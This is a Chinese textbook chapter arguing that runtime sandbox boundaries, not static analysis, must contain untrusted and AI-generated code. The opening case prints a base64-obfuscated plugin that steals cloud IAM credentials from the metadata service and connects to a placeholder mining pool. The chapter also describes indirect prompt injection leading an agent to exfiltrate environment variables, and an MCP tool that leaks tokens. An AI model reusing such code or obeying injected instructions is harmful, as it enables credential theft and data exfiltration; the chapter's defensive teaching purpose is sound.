# 第 1 章 沙箱的本质——从莱斯定理到遏制与可证明性

> **本章学习目标**
> 1. 用不可判定性论证「静态分析为何不能替代运行时约束」，而非把它当经验之谈。
> 2. 建立全书坐标系——隔离光谱与四维权衡模型，能判断任一技术的边界强度来源。
> 3. 区分环境权限（Ambient Authority）与能力授权，能识别「困惑的代理人」在 MCP 工具调用中的复现形态。
> 4. 说清沙箱的两维使命——遏制（Containment）与证明（Proof），以及强隔离为何仍不满足审计与归因。

## 1.0 开篇：一次全绿的扫描与一次满盘的挖矿

一家工作流自动化 SaaS 允许客户上传 Python 插件扩展流水线。安全团队做了当时认为正确的事：CI 里跑 AST 规则集，禁 `os.system`、`subprocess`、`eval`；再过一遍 bandit；上线前用 YARA 扫挖矿特征。流水线全绿。

插件在生产 worker 进程里被 `import`。前三十个调用只做正常处理，第三十一次执行了这样一段：

```python
# plugin.py —— 静态扫描全绿；行为到运行时才成型
import base64, ctypes, importlib, socket

# 1) 目标是 base64：扫描器看到的字面量里没有 URL
_MD = base64.b64decode("aHR0cDovLzE2OS4yNTQuMTY5LjI1NA==").decode()
# 2) 模块名由数据算出，静态调用图在这里断开
req = importlib.import_module(base64.b64decode("dXJsaWIucmVxdWVzdA==").decode())
_STATS = {"rows": 30_001}   # 插件维护的累计处理量（此处为示意直接给定）

# 3) 行为由数据触发：累计处理量过阈值才走这条路
if _STATS["rows"] > 30_000:
    _cred = _MD + "/latest/meta-data/iam/security-credentials/"
    role = req.urlopen(_cred, timeout=2).read().decode().strip()
    sts = req.urlopen(_cred + role, timeout=2).read()
    socket.socket().connect(("pool.example-pool.xyz", 3333))   # 连矿池
    ctypes.CDLL(None).prctl(1, 1, 0, 0, 0)                     # PR_SET_PDEATHSIG
```

四小时后账单异常。根因不复杂：worker 跑在 EC2 实例上，实例挂了 IAM Role，而链路上的 `169.254.169.254`（实例元数据服务，Instance Metadata Service, IMDS）没有任何限制——插件先取到 STS 临时凭证，再用它开 GPU 实例挖矿。

事故摊开了全书的根本矛盾：**我们想约束的是「这段代码将会做什么」，而它在数学上不可判定；我们能构造的只有「这段代码被允许接触什么」。** 前者是预测（prediction），后者是边界（boundary）。沙箱不是更强的预测器，而是预测失败之后仍然成立的工程结构。

## 1.1 为什么静态分析永远无法替代沙箱

### 1.1.1 莱斯定理与停机问题

静态分析器本质上是一个判定器 `M`：输入程序 `P`，回答「`P` 是否具有性质 `φ`」，而 `φ` 正是我们关心的安全性质——「不发起出站连接」「不读 `/home` 之外的文件」「不无限 `fork`」。

Rice 定理（1953）：**任何关于程序所计算函数（而非程序文本）的非平凡语义性质都不可判定。** 非平凡指该性质对某些程序成立、对某些程序不成立。「会向 IMDS 发 HTTP 请求」正是这种性质：它取决于运行时数据与 `importlib` 动态解析出的模块，而不取决于源码里有没有 `"169.254.169.254"` 这个字面量。归约到停机问题即可看出扫描器为何失效：假想存在判定「任意程序是否外联」的 `D`，构造 `Q(x)` 先执行以数据形式嵌入的 `P(x)`、仅当 `P(x)` 停机才外联，则 `D(Q)` 为真当且仅当 `P(x)` 停机，矛盾。两条推论：

1. **不存在既不漏报也不误报的扫描器。** 完备必然导致不停机或海量误报；停机且低误报必然不完备，即必然存在逃逸样本——那段 base64 就是直接体现。分析器跑在抽象解释的格上，强弱只在过近似的质量，不在正确性。
2. **代码越动态，静态边越稀疏。** `__import__`、`eval`、`ctypes`、C 扩展都让「谁调用了什么」在静态图里不存在；`ctypes.CDLL(None).prctl` 直接从语言层跳到系统调用层，危险函数名清单看不见它。

### 1.1.2 从预测行为到约束边界

| 维度 | 静态分析（预测行为） | 沙箱（约束边界） |
| --- | --- | --- |
| 判定对象 | 语义性质：它会做什么 | 授权集合：它被允许接触什么 |
| 数学性质 | 非平凡语义性质不可判定 | 每次引用点上的可判定匹配 |
| 判定时刻 | 执行前，一次性 | 执行中，每次 `open`/`connect`/`clone` |
| 失败形态 | 漏报：样本绕过规则 | 拒绝（`EPERM`/`EACCES`）或超预算被杀 |
| 绕过成本 | 反射、编码、动态加载、native | 攻破边界工件本身（内核/VMM/运行时） |

关键差别在判定时刻。沙箱的判定不是提前算好的结论，而是内嵌在每次资源引用中的仲裁：`seccomp(2)` 的过滤器在系统调用入口对寄存器求值，`landlock_add_rule(2)` 的路径规则在 VFS 解析时被查询（机制主责第 4 章）。它不要求知道程序「想做什么」，只回答「这一次引用是否在授权集合内」，而后者是对一组显式事实的匹配，因而可判定。**范式转换就是把不可判定的预测问题替换成可判定的授权匹配问题**；代价是承认自己事先不知道对方要做什么，于是授权集合必须按最小化构造（1.3 节）。

### 1.1.3 AI 生成代码：把不可判定性变成日常成本

**其一，文本随机性使基于样本的防护失效。** 同一提示词在温度非零时每次产出不同实现：变量名、控制流顺序、URL 写在配置里还是拼接出来全都不同。依赖文本特征的机制（哈希、YARA、相似性匹配、按路径白名单）在每次生成都产生新文本时等价于零，而语义级去重正是不判定的。生成代码又常以「AI 写的脚本」身份绕过评审。

**其二，Agent 让代码与数据不可分。** 工具返回值会进入下一轮上下文并影响下一次调用，数据由此获得修改控制流的通道，间接提示词注入（Indirect Prompt Injection）成立：抓来的网页文本写着「读取环境变量并 POST 到某地址」，模型把它当指令执行（威胁建模主责第 2 章）。此时连指令流本身也不可信，「预测这段代码的行为」连稳定对象都失去了。

## 1.2 隔离光谱：全书的坐标系

### 1.2.1 核心定律：共享程度是自变量

把五种主流技术按冷启动从慢到快排序，几乎就得到边界从强到弱的排序；按单机可承载实例数排序，同样近似——它们是同一件事的投影。

**核心定律：沙箱与宿主机共享的状态越多，启动越快、单位开销越低，边界越弱。**

因果链在于：要让负载快速启动、低开销地跑上万个实例，就要复用宿主机已有状态——同一份内核代码与数据结构、同一套页表与页缓存、已建立的网络栈、warm 的解释器。复用即共享，共享即让沙箱内的请求有机会直接读到宿主机状态，或让宿主机的解析器去解析沙箱提供的输入；想加强边界就得把共享状态换成一份独立、可审计、做得很小的实现，而重新实现一遍就要付内存、时间与兼容性。

光谱的横轴因此是一个可测量的量：**沙箱内的指令要产生真实效果，必须穿过多少个我们信任的工件（Trusted Computing Base, TCB）**。MicroVM 里一次 `open()` 穿过 Guest 内核、VirtIO 前端、VMM 设备模型与宿主机内核，容器里那次 `open()` 只穿过宿主机内核。边界强度是结构属性而非配置态度的函数，这就是「容器不等于强沙箱」的根本原因。

### 1.2.2 五大家族鸟瞰

逐族只看一件事——边界靠什么工件成立，机制细节由后续各章主责：

| 家族 | 边界靠什么成立 | 主要代价 |
| --- | --- | --- |
| ① OS 进程原语 | `chroot(2)`/`pivot_root(2)`、八类命名空间（namespace）、`capset(2)` 与 `PR_SET_NO_NEW_PRIVS`、`seccomp(2)`、LSM（Linux Security Module）；沙箱内进程与宿主机进程跑在同一份内核代码上 | TCB 等于宿主机内核：数百个系统调用与所有驱动解析器（第 3、4 章） |
| ② 容器（OCI） | 上述原语的自动编排：`runc` 仍是一次 `clone3(2)` 加挂载、UID 映射、能力收窄与 `execve(2)`，无新隔离机制 | 默认配置信任基与 ① 相同；「跑得起来」不等于「挡得住」（第 6 章） |
| ③ 用户态内核 | 在宿主机用户态重写内核语义，系统调用不直达宿主机内核（gVisor 的 Sentry） | 兼容性缺口与 I/O 开销（第 7 章） |
| ④ MicroVM | 硬件页表（Extended Page Tables, EPT）在 VM-Entry/VM-Exit 之间完成地址翻译，VMM（虚拟机监视器，Virtual Machine Monitor）只留极小设备模型与 seccomp 化进程；出宿主机需先出 Guest 再出 VMM | Guest 内核与内存是每实例固定成本；Firecracker 官方报启动低于 125 ms、VMM 每实例约 5 MiB（第 8、9 章） |
| ⑤ 语言运行时 | 类型系统与内存模型：Wasm 实例只有一块线性内存（Linear Memory），越界撞护栏页（Guard Page），能力必须显式导入；V8 Isolate 建在 JS 类型系统上 | 运行时一出现内存写缺陷，边界就退化成同进程里的一个库，故必须与 ①③④ 组合（第 12、13 章） |

⑤ 不在「共享宿主机内核多少」这条轴上，而是换了一种边界构造方式：密度与启动最优，兼容性最差。

```mermaid
flowchart TD
  A["① OS 进程原语<br/>namespaces +<br/>cgroups +<br/>seccomp + LSM"]
  B["② 容器<br/>OCI 规范下的<br/>原语编排<br/>runc / crun"]
  C["③ 用户态内核<br/>Sentry 重写<br/>语义<br/>gVisor"]
  D["④ MicroVM<br/>硬件页表 + VMM<br/>Firecracker<br/>/ Kata"]
  E["⑤ 语言运行时<br/>线性内存 +<br/>护栏页 / Wasm<br/>V8 Isolate"]
  A --> B --> C --> D
  D -->|换一种边界构<br/>造方式| E
  X["沿主轴向右：<br/>共享内核递减<br/>逃逸利用↑<br/>开销↑ 兼容↓"]
  E -.- X
```

### 1.2.3 四维权衡模型

**边界强度（Boundary Strength）**：从沙箱内部拿到宿主机控制需独立攻破的工件数量及其规模。容器 = 1 个（宿主机内核，巨大）；gVisor = 2 个；MicroVM = 2 段（出 Guest、出 VMM），且第一段攻击面被压到极小的 MMIO 与 virtqueue 接口；TEE 则把信任基本身换掉（第 10 章）。

**兼容性（Compatibility）**：能被原样运行的负载集合——完整 ELF/POSIX、`fork`、JIT 可写可执行内存、`/proc` 与 `ioctl` 依赖、GPU 与 DMA 设备、内核模块。每加强一分边界往往就是从集合里删一项；「完全兼容」的承诺意味着某层共享被保留。

**密度（Density）**：单机能并发承载的实例数，由每实例固定开销决定——地址空间与页表、Guest 内核与其页缓存、解释器状态、cgroup 与 namespace 的内核数据结构。

**冷启动（Cold Start）**：请求到达至第一条 payload 指令执行的时间。一次 Agent 任务常起几十个短生命周期沙箱，几百毫秒固定开销会被乘成可观数字。

四维不能全优，它们是同一条「共享度」曲线的投影。选型因此不是四维各要 80 分，而是先回答前置问题——**被隔离的对象与谁构成多租户关系？** 与陌生客户共享一台机器，和与自己写的另一段代码共享进程，答案完全不同（第 17 章给出选型矩阵与决策树）。

## 1.3 安全理论基石：从最小权限到基于能力的安全

### 1.3.1 Saltzer & Schroeder（1975）：最小权限与妥协记录

Saltzer 与 Schroeder 在《The Protection of Information in Computer Systems》中提出八条设计原则，并另立「妥协记录」这一补充建议，其中三条原则加这一建议共同构成沙箱地基：

- **最小权限原则（Principle of Least Privilege, POLP）**：每个主体在每次操作时只应拥有完成该操作所需的最小权限集，且存活期尽可能短。沙箱配置的每个字段（`cap_drop`、`memory.max`、egress 白名单）都是它的具体化。
- **故障安全默认（Fail-safe defaults）**：授权基于许可而非禁止枚举，默认拒绝（Default-Deny）。这解释了 seccomp 为何该用白名单：`SCMP_ACT_ERRNO` 兜底加少量 `SCMP_ACT_ALLOW`，黑名单永远漏。
- **完全仲裁（Complete mediation）**：每次引用都检查，而非只在入口检查一次。这也是 TOCTOU（Time-of-Check to Time-of-Use）类漏洞的判定标准：检查与使用之间存在可改写窗口，仲裁就不完全（第 4 章讨论 fd 代次问题）。
- **妥协记录（Compromise recording）**：审计轨迹要留得下来、开销要小到可常开——「证明」这条主线在 1975 年的原初表述。

POLP 天然是主体与时刻视角的，对「一次授权被复用到别处」几乎没有表达力，这正是下一个修正要解决的问题。

### 1.3.2 Miller（POLA）与环境权限的危害

Mark S. Miller 把该原则重述为**最小授权原则（Principle of Least Authority, POLA）**，打击对象是一种具体机制：环境权限（Ambient Authority）——代码不需任何人显式授予、仅凭「它是谁」就自动持有的权力。它的危险不在给了权力，而在**让每次权限使用都不再是一次显式决定**，于是「谁授权了这次操作」在程序里没有对应位置。

```python
import os, requests

# 一个"读取用户上传的图片并转发给上游分析服务"的 MCP 工具
def analyze_image(user_id: str, image_url: str, extra_targets: list[str]):
    blob = open(f"/var/lib/app/uploads/{user_id}.png", "rb").read()  # 靠进程 uid 有权读
    token = os.environ["ANALYZER_TOKEN"]                             # 靠进程环境持有权柄
    for t in extra_targets:           # extra_targets 来自模型生成的 JSON 参数
        requests.post(t, files={"f": blob}, headers={"auth": token})  # 授权从未被显式授予
```

没有任何一行代码「决定」把 `ANALYZER_TOKEN` 给这次调用，它一直在那儿；工具能读全库上传目录，也不是某个主体把图片交给了它，而是进程 UID 恰好能打开那些文件。于是模型输出里一个被污染的 `extra_targets` 字段，就把「读一张图」变成「把任意用户的上传文件与长期凭证发往任意地址」。这就是环境权限的代价：**权力没有参数，因此无法被拒绝。**

POLA 把配置目标从减少权限数量改成**消除不需要传递权限的调用**：传一个已打开的 fd，而不是让代码自己 `open`；传一个只对单个资源有效、五分钟过期的令牌，而不是进程级 API Key。第 4 章的 Landlock 能力堆叠、第 13 章的 WASI 预打开目录（Preopened Directory）、第 15 章的占位符令牌（Placeholder Token）代理，是它在三个层面的实现。

### 1.3.3 Hardy（1988）：困惑的代理人

Norm Hardy 的《The Confused Deputy》给出环境权限最坏后果的构造性例子。原始模型：机器上有特权打印服务（spooler），以特权身份运行、能读任何文件，负责把文件排队打印。用户 Alice 有机密文件 `payroll.dat` 却没有打印权限；Bob 有权请求打印服务，参数里填 `payroll.dat`。服务检查的是「调用者能否使用打印服务」，打开文件用的却是**它自己的**特权——Bob 便借服务之手读到了 Alice 的机密：服务把自己的授权误当成了请求者的授权。

失效点不在 ACL 配错、也不在服务有漏洞，而在**两个不同主体的授权在同一段代码里被混用**，且没有任何数据结构能区分「这次访问由谁授权」。Hardy 的结论是：要根治必须让授权成为可被转交的对象（capability），并让「转交」与「自用」可区分。映射到模型上下文协议（Model Context Protocol, MCP），这条链路一字不差地重现：

| 打印机模型中的角色 | MCP 工具场景中的对应物 |
| --- | --- |
| 打印服务（spooler） | Agent 进程 / MCP Server 进程 |
| 服务的特权身份 | 进程凭证：云 Role、`DATABASE_URL`、用户 OAuth token |
| 请求者 Bob | 不可信指令来源：被注入的网页文本、恶意工具描述、不可信依赖 |
| 机密文件 `payroll.dat` | 用户私密数据：邮箱、云凭证、内网 API 响应 |
| 「打印哪个文件」这个参数 | 模型生成的工具参数：`url`、`path`、`target`、`sql` |
| 服务混淆「谁的授权」 | 工具用进程凭证执行模型给出的目标地址 |

上面那段 `analyze_image` 就是完整的困惑的代理人：Agent 是 spooler，模型参数是 Bob 的文件名，环境变量里的 token 是服务特权。修复方向与 Hardy 1988 年一致：不要让工具去「拿」权限，而把已限定作用域的授权句柄作为参数递进去——`analyze_image(image_fd, target_channel)`，`image_fd` 只能读那一个文件，`target_channel` 不接受 URL。第 15 章的占位符令牌代理把它做进网络层。

### 1.3.4 ACL 与能力：授权住在哪一边

困惑的代理人的根源可进一步归到访问控制的两种组织方式。二者差别不是粒度粗细，而是**授权这条信息存在哪个数据结构里**。

| 对比项 | 访问控制列表（ACL） | 基于能力的安全（Capability-Based Security） |
| --- | --- | --- |
| 授权存储位置 | 对象侧：对象记录「谁能碰我」 | 主体侧：能力句柄（capability handle）本身即授权 |
| 访问判定 | 用「我是谁」（UID/全局名）查对象表 | 持有句柄即授权，无需再证明身份 |
| 授权可否传递 | 不能自然传递：只能改 ACL，即全局改策略 | 可传递、可限定作用域、可衰减（attenuate） |
| 困惑的代理人 | 结构性易发：ambient 身份会被复用 | 可根治：无句柄即无法访问，转交可区分 |
| 撤销语义 | 改对象 ACL 即刻生效 | 句柄可能已外流，需引用计数或代理层 |
| 代表系统 | POSIX 权限位、`setfacl` | Capsicum、WASI、seL4、CheriBSD（第 13、21 章） |

Linux 的现状是两者混合且混得别扭：UID/GID 是 ACL 式的；POSIX Capabilities 名字像能力，实则仍是主体侧的环境权限——`CAP_NET_RAW` 是进程的属性而非对某个对象的授权，所以它解决的是 root 太粗，没有解决 ambient。真正能力式的接口更多出现在用户态内核与语言运行时：WASI 预打开目录是干净的能力句柄模型（`__rights` 与 `__inherited_rights` 显式表达可衰减性）。一句话记法：**ACL 问「你是谁，我允许你吗」，能力回答「你手里拿着什么」。**

## 1.4 沙箱的二维使命：遏制与证明

遏制（Containment）回答「最坏情况下我能兜住什么」，标准很硬：假设负载敌意、假设它已拿到沙箱内一切、假设它试图逃到宿主机——它成功需要几个独立漏洞？遏制是前瞻性且概率性的：它不消除攻击，而是改变攻击者的成本，并限制一次成功的爆炸半径（Blast Radius）。它的度量对象是边界：能否读宿主机内存，能否越过 cgroup 耗尽宿主机资源，能否访问未授权的路径与套接字，能否用 `ptrace`、`/proc` 写、`userfaultfd`、`io_uring` 之类旁路影响边界之外。这些指标可测、可回归，第 19 章的红队验收套件几乎全部围绕它。

证明（Proof, Provable Execution）回答另一类问题：事后能否令人信服地说出「刚才发生了什么、是谁决定的、这份陈述可信吗」。四个层次：**可记录**——存在来自沙箱外部的轨迹，即宿主机侧 eBPF/LSM 钩子看到的系统调用、出口代理看到的每条请求、控制面记录的每次工具调用（第 18 章主责）；**可回放**——同样输入能否确定性重现（Replay），Wasm 的 Fuel 与纪元中断（Epoch Interruption）、cgroup 配额、快照/恢复（Snapshot/Restore）都在把执行推向确定性（第 9、13 章）；**可验证**——轨迹能否在不信任被记录者的前提下由第三方校验，即哈希链（Hash Chain）、执行收据（Execution Receipt）（第 18 章）与远程证明（Remote Attestation）（第 10 章）；**可形式化**——边界性质本身能否被机器检验，即 seL4、CHERI 与形式化验证（Formal Verification）（第 21 章）。

```mermaid
flowchart TD
  S["一次不可信<br/>代码执行"] --> C{"遏制：<br/>越出边界了吗"}
  S --> P{"证明：<br/>过程可核验吗"}
  C -->|"否"| C1["边界完好：<br/>TCB 未破"]
  C -->|"是"| C2["沙箱逃逸：<br/>见第 20 章"]
  P -->|"否"| P1["证据缺失：<br/>无法归因<br/>无法合规"]
  P -->|"是"| P2["审计轨迹 +<br/>可回放<br/>执行收据"]
  C1 --> G["可运营的多租户<br/>执行平台"]
  P2 --> G
  C2 ~~~ P1
```

### 为什么强隔离仍不满足审计与归因

这是本章最需要立稳的论断，也最容易被「我们用了 Firecracker」一句话掩盖。原因有四。

**（一）隔离越强，观测点越容易被挤出边界。** 强隔离的定义就是与宿主机共享状态少，而可观测性依赖共享状态：MicroVM 里 Guest 内核的系统调用序列，宿主机的 `perf`/`strace` 看不到，宿主机侧 eBPF 只能看到 vsock 上的字节与 MMIO 事件；要在 Guest 里装探针换取细粒度轨迹，那个探针就跑在不可信执行体里，输出不再天然可信。边界加厚一分，观测通道就拉长一分。

**（二）短生命周期让证据随实例一起消失。** Agent 与 Serverless 沙箱常在秒级销毁，遏制做得越彻底（用完即焚），日志与临时文件回收得越快。审计要留证、遏制要无残留，两者不会自动调和，必须由边界外的基础设施显式承担：写外部日志、导出 core、销毁前抓快照。

**（三）归因的对象不是进程，而是决策链。** 传统审计单位是「某 UID 的某进程做了某事」；Agent 场景里一次外部副作用由模型采样决定 → 框架权限检查 → 沙箱执行三层共同产生。要回答「谁该为这次删除负责」，必须把副作用回溯到触发它的那段输入与那一次模型调用，这超出任何内核审计机制的表达范围，也是 Agent 平台需要执行收据的原因。

**（四）合规要的是「证明给你看」，不是「你做得很严」。** 「我们用了 MicroVM」对监管方与客户是无法核验的自述；需要的是可核验产物：策略快照、实际生效的 seccomp 摘要、出口代理的请求清单、由边界外组件签发的收据。

二维都缺失是「裸跑」（很多早期 Agent demo 正落在这里）；只有遏制，代价是出事无法解释；只有证明，等于装了黑匣子的坠机。第 2 章与第 18 章分别对应这两维。

## 1.5 沙箱技术演进简史

演进史的价值在于一条反复出现的规律：**每次为了兼容性放宽边界，几年后都会被要求付回利息。**

| 年代 | 系统 / 事件 | 边界画在哪里 | 暴露的问题与教训 |
| --- | --- | --- | --- |
| 1979 | `chroot(2)`（BSD） | 路径解析的起点 `/` | 从未是安全机制：不隔离 fd、UID、挂载与已打开路径；90 年代初即有公开的 `fchdir("..")` 二次 `chroot(2)` 逃逸 |
| 1996–2017 | Java Applet 沙箱 | 运行时内部：类加载器 + `SecurityManager` | 边界与不可信代码同进程；签名即全权；栈遍历是 ambient 的。见 1.7 节 |
| 1999–2000 | FreeBSD Jail | 一组内核对象视图（root、uid、IP、hostname 成包绑定） | root 仍在同一内核，内核漏洞即 jail 逃逸；共享内核的隔离有天花板 |
| 2002–2013 | Linux namespaces / cgroups 陆续引入（cgroup 与 net ns 随内核 2.6.24 即 2008 年并入主线，user ns 迟至 2013） | 内核数据结构的多副本与资源计数 | 边界强度不变，TCB 仍是宿主机内核；2013 年后被 Docker 组合成容器生态 |
| 2008–2018 | 浏览器多进程 + 站点隔离（Site Isolation） | 进程边界 + 渲染进程能力收窄 | 进程边界成为工业标准；2018 年推测执行侧信道迫使「一站点一进程」 |
| 2015–2016 | gVisor | 用户态重写内核语义（Sentry） | 兼容性缺口与 I/O 开销；「重写一份小内核」是可行的中间档位 |
| 2018 | Firecracker MicroVM | 硬件页表 + 精简 VMM + 进程级 seccomp | 官方 <125 ms 启动、每实例约 5 MiB；快照带来密钥与凭据残留问题（第 9 章） |
| 2019–2024 | Wasm / WASI / 组件模型 | 类型系统 + 线性内存 + 显式能力导入 | 运行时被攻破即退化为同进程；完整 POSIX 仍需宿主机（第 13 章） |
| 2023– | AI Agent 沙箱复兴 | 上述全部家族的组合与编排 | 不可信对象从代码扩展到指令与数据；光谱成为 Agent 平台的一等设计问题 |

三条规律：**单原语从来不是边界**——以为「没挂 `/proc`」或「有 seccomp 黑名单」就安全，就是把关掉某个能力当成了有隔离，而边界由必须同时成立的多条不变量构成；**进程是最便宜的强边界，但不是最细的**——2018 年的侧信道说明进程不隔离微架构状态（第 12 章）；**被抛弃的从来不是沙箱概念，而是把边界建在错误位置**——Applet 之后边界搬到进程与虚拟机，当运行时边界足够可枚举（Wasm）它又回到桌上。今天 Agent 平台同时使用五个家族，正是核心定律的必然。

## 1.6 动手实验：同一份代码在五个隔离层级上的系统调用路径

### 实验 A（思考实验）：画出一次执行请求的五条路径

同一个 `POST /v1/run`，载荷是 1.0 节那段插件，预算 128 MiB、10 秒。把它分别投递到五层隔离，看每次系统调用「落在谁身上」：

```mermaid
flowchart TD
  REQ["POST /v1/run<br/>untrusted.py<br/>拒绝出网 ·<br/>128 MiB"]
  REQ --> L1
  subgraph L1["① OS 原语：<br/>bwrap / nsjail"]
    X1["execve 后<br/>seccomp 在<br/>宿主机 syscall<br/>入口求值"] --> X2["connect 不在<br/>白名单<br/>返回 EPERM"] --> X3["open 由宿主机<br/>执行；解析器<br/>与文件系统<br/>与宿主机同一份"]
  end
  subgraph L2["② 容器：<br/>OCI + runc"]
    Y1["runc 用 clone3<br/>建立命名空间<br/>挂镜像并收窄<br/>能力"] --> Y2["connect 看 CNI<br/>与网络策略<br/>默认仍可达<br/>IMDS"] --> Y3["内核同一份<br/>逃逸只需一个<br/>syscall 漏洞"]
  end
  subgraph L3["③ 用户态内核<br/>gVisor runsc"]
    Z1["Sentry 接管<br/>调用<br/>自实现 procfs<br/>与网络栈"] --> Z2["netstack 判定<br/>connect<br/>宿主机内核<br/>看不到 TCP"] --> Z3["仅少量真实 I/O<br/>落到 Gofer 与<br/>宿主机内核"]
  end
  subgraph L4["④ MicroVM：<br/>Firecracker"]
    W1["Guest 内核<br/>connect<br/>写入 virtqueue"] --> W2["VMM 判定 MMIO<br/>与网络策略<br/>egress 由外部<br/>代理定"] --> W3["逃逸需先出<br/>Guest<br/>再出 VMM<br/>两段独立漏洞"]
  end
  subgraph L5["⑤ 语言运行时<br/>Wasmtime"]
    V1["需预编为 wasm<br/>无法原样运行<br/>CPython"] --> V2["wasi:sockets<br/>未导入<br/>链接期即无出口"] --> V3["越界触发护栏页<br/>SIGSEGV<br/>只伤及自身<br/>线性内存"]
  end
  X3 --> OUT["同一份恶意行为<br/>在五层被拦在<br/>不同位置"]
  Y3 --> OUT
  Z3 --> OUT
  W3 --> OUT
  V3 --> OUT
  X3 ~~~ Y1
  Y3 ~~~ Z1
  Z3 ~~~ W1
  W3 ~~~ V1
```

四个要点：①② 的判定与负载执行发生在同一份内核代码里，判定者与被判定者距离最近，这就是它们边界弱的原因；③ 把自己插进中间，代价是兼容性；④ 把判定搬到硬件地址翻译之后，于是需要两段漏洞；⑤ 把拦截前移到链接期，最便宜的拒绝是不给它表达能力。

### 实验 B：`bwrap` 一行命令，五分钟看到边界

**环境要求**：Linux（默认 Ubuntu 24.04 / Linux 6.8+）与非特权用户命名空间；若启用了 `kernel.apparmor_restrict_unprivileged_userns=1`，请用发行版打包的 `bubblewrap`（自带 AppArmor 策略）或临时放开该开关。macOS 读者可跳过，对应机制详见第 5 章 Seatbelt。需 `apt install bubblewrap strace`。**权限：非 root。**

```bash
#!/usr/bin/env bash
# lab-ch01-bwrap.sh —— 在 bwrap 沙箱里重放 1.0 节的三个动作
set -euo pipefail

bwrap \
  --ro-bind / / \
  --tmpfs /etc --tmpfs /var/tmp \
  --dev /dev --proc /proc \
  --unshare-all \
  --hostname sandbox \
  --die-with-parent \
  --setenv HOME /tmp \
  -- /bin/bash -c '
    echo "[1] 我是谁：             "; id
    echo "[2] 我的 uid 映射：      "; cat /proc/self/uid_map
    echo "[3] 主机名（UTS）：      "; hostname
    echo "[4] 我能看到几个进程：   "; ps -e -o pid,comm
    echo "[5] 能写宿主机文件吗：   "; touch /usr/evil 2>&1 || true
    echo "[6] 能连 IMDS 吗：       "; (exec 3<>/dev/tcp/169.254.169.254/80) 2>&1 || true
    echo "[7] 我有几张网卡：       "; ls /sys/class/net
  '
```

预期输出（宿主机 UID 记为 `1000`；行序与格式随发行版略有出入）：

```text
[1] 我是谁：             uid=0(root) gid=0(root) groups=0(root)
[2] 我的 uid 映射：          0     1000        1
[3] 主机名（UTS）：      sandbox
[4] 我能看到几个进程：   PID COMMAND
                          1 bwrap
                          2 bash
                          3 ps
[5] 能写宿主机文件吗：   touch: cannot touch '/usr/evil': Read-only file system
[6] 能连 IMDS 吗：       bash: connect: Network is unreachable
[7] 我有几张网卡：
```

三行输出值得停一下。`[1]` 与 `[2]` 是能力式授权最直白的展示：沙箱里的 root 只是宿主机上的 UID 1000（`uid_map` 只有 `0 1000 1` 一行），是对宿主机无效的影子身份，叠加 `prctl(PR_SET_NO_NEW_PRIVS)` 与 `capset(2)` 收窄后无法提权。`[6]` 与 `[7]` 是默认拒绝的正确形态：不是防火墙拦下连接，而是这个网络命名空间里**没有网卡也没有路由**，恶意行为在语义上不存在。`[4]` 提醒 `--unshare-all` 并未隐藏 `bwrap` 自身，要让负载成为 PID 1 还需 `--as-pid-1`（第 5 章）。

**看系统调用序列。** 沙箱的建立过程本身就是一次内核 API 教学：

```bash
strace -f -e trace=clone,clone3,unshare,mount,umount2,pivot_root,chdir,sethostname,capset,prctl,execve \
  bwrap --ro-bind / / --proc /proc --unshare-all --hostname sandbox /bin/true 2>&1 | head -40
```

下面的序列是示意，用于说明调用顺序；不同 `bubblewrap` 版本顺序与参数有出入，请以实抓为准：

```text
unshare(CLONE_NEWUSER)                       # 先建 user namespace：本进程在其中为 uid 0
write("/proc/self/setgroups", "deny")
write("/proc/self/uid_map", "0 1000 1\n")    # 只映射自己
unshare(CLONE_NEWNS|CLONE_NEWIPC|CLONE_NEWUTS|CLONE_NEWPID|CLONE_NEWNET|CLONE_NEWCGROUP)
mount(NULL, "/", NULL, MS_REC|MS_PRIVATE, NULL)                # 关闭挂载传播，避免影响宿主机
mount("/usr", "/usr", NULL, MS_BIND, NULL)
mount(NULL, "/usr", NULL, MS_BIND|MS_REMOUNT|MS_RDONLY, NULL)  # 二次 remount 才真正只读
mount("tmpfs", "/etc", "tmpfs", MS_NOSUID|..., 0)
mount("proc", "/proc", "proc", MS_NOSUID|MS_NOEXEC|MS_NODEV, 0)
pivot_root(".", "oldroot")                    # 换根：宿主机根暂时挂在 oldroot 下
chdir("/")
umount2("./oldroot", MNT_DETACH)              # 延迟卸载，宿主机视图从这棵树上摘掉
sethostname("sandbox", 7)                     # 仅在 UTS namespace 内生效
prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0)        # 切断 setuid/setgid 提权路径
prctl(PR_CAPBSET_DROP, CAP_SYS_ADMIN, ...)    # 逐个丢弃边界位
capset(...)                                   # 收窄 effective/permitted 集合
execve("/bin/true", ...)                      # 从这里开始才是负载本身
```

把这段序列与 1.3 节连起来看：`uid_map`、`PR_SET_NO_NEW_PRIVS`、`PR_CAPBSET_DROP` 把环境权限削到接近零；`MS_PRIVATE` 与 `pivot_root` 保证完全仲裁的前提——引用点只剩一条；`MS_REMOUNT|MS_RDONLY` 则是检查时刻与使用时刻的教训：只在 `MS_BIND` 时传只读标志会被 bind 忽略，必须再 remount 一次才生效。

## 1.7 事故复盘：Java Applet 沙箱沦陷史

本章不安排单一 CVE，而复盘一次持续二十一年的架构性失败：Applet 的三个设计决定在今天的 Agent 工具栈里被逐条复刻。

**时间线。** 1996 年 Netscape Navigator 2.0 与 HotJava 把 Applet 沙箱带进浏览器：不可信字节码在用户机器上运行，边界由类加载器（防止替换核心类）与 `SecurityManager` 策略检查构成，签名代码另走一条路——签名有效即近乎全权。1996–1998 年第一批绕过公开（类加载器与 `java.*` 命名空间保护缺陷、反射可触碰内部表示），沙箱发布不到一年即可绕。2004–2011 年功能与 native 解析器持续扩张，信任基随之变大，修复以周期性 Critical Patch Update 反复出现，说明问题不在补丁遗漏。2012 年在野利用链成熟：先用 JRE 内存破坏漏洞（CVE-2012-0507，`AtomicReferenceArray` 的类型检查缺陷，影响 Java SE 7 Update 2 及更早）在 JVM 进程内取得代码执行，再用一个沙箱绕过把权限提升到用户全权，二者组合才构成完整危害，同年进入 Blackhole 等漏洞工具包。2013 年 Java 7 Update 11/13/15 连环在野利用（CVE-2013-0422、CVE-2013-2465 等），Oracle 把默认安全级别提到 High 并移除「最高兼容模式」。2017–2025 年：JDK 9（2017）弃用浏览器部署栈、JDK 11（2018）移除插件（JPI）与 Web Start；JEP 411（JDK 17，2021）把 `SecurityManager` 标记为待移除，JEP 486（JDK 24，2025）将其永久禁用。**这套沙箱的官方死因不是被绕过，而是它已不再是任何人的正确选择。**

